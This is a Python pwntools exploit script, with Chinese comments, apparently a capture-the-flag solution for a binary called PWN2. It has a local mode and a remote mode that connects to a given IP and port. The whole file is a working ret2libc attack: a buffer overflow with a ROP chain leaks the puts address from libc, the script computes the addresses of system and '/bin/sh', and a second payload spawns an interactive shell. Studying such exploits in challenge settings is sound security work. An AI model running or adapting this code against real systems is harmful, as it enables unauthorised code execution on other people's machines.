#!/usr/bin/env python3
"""
PWN2 Exploit - ret2libc
按照你提供的核心逻辑，稳定版本
"""

from pwn import *

context(os='linux', arch='amd64', log_level='info')

# ========== 连接 ==========
# LOCAL = False  # 远程模式
LOCAL = True

if LOCAL:
    p = process('./PWN2')
else:
    p = remote('1.14.71.254', 28427)

elf = ELF('./PWN2')

# ========== Gadgets ==========
POP_RDI = 0x400c83
RET = 0x4006b9

# ========== 已知 libc 偏移（与你的代码一致）==========
LIBC_PUTS_OFFSET = 0x0809c0
LIBC_SYSTEM_OFFSET = 0x04f440
LIBC_BINSH_OFFSET = 0x1b3e9a

# ========== 地址 ==========
PUTS_GOT = elf.got['puts']
PUTS_PLT = elf.plt['puts']
ENCRYPT = elf.sym['encrypt']
MAIN = elf.sym['main']

# ========== IO Helper ==========
def sal(a, b):
    p.sendlineafter(a.encode(), b)

# ========== Phase 1: Leak puts@libc ==========
log.info("[Phase 1] Leaking puts@libc...")

payload = b'\x00' + b'a' * 0x57
payload += p64(POP_RDI)
payload += p64(PUTS_GOT)
payload += p64(PUTS_PLT)
payload += p64(MAIN)   # 返回main而不是encrypt，便于接收输出

sal('choice!', b'1')
sal('encrypted', payload)

# 提取泄露的地址
p.recvuntil(b'Ciphertext\n\n')
leak_data = p.recvline().strip()
# puts 返回的地址以 \x7f 结尾
if b'\x7f' in leak_data:
    puts_leak = u64(leak_data[leak_data.index(b'\x7f')-5:leak_data.index(b'\x7f')+1].ljust(8, b'\x00'))
else:
    # 某些情况下输出包含ASCII字符，取最后8字节尝试
    puts_leak = u64(leak_data[-8:].ljust(8, b'\x00'))

log.success(f"puts@libc = {hex(puts_leak)}")

# ========== 计算 libc 基址 ==========
log.info("[Phase 2] Calculating system & /bin/sh...")
libc_base = puts_leak - LIBC_PUTS_OFFSET
system = libc_base + LIBC_SYSTEM_OFFSET
binsh = libc_base + LIBC_BINSH_OFFSET

log.success(f"libc_base = {hex(libc_base)}")
log.success(f"system    = {hex(system)}")
log.success(f"/bin/sh   = {hex(binsh)}")

# ========== Phase 2: Get shell ==========
log.info("[Phase 3] Triggering system('/bin/sh')...")

payload2 = b'\x00' + b'a' * 0x57
payload2 += p64(RET)        # 栈对齐
payload2 += p64(POP_RDI)
payload2 += p64(binsh)
payload2 += p64(system)

sal('choice!', b'1')
sal('encrypted', payload2)

log.success("=== Got Shell! ===")
p.interactive()
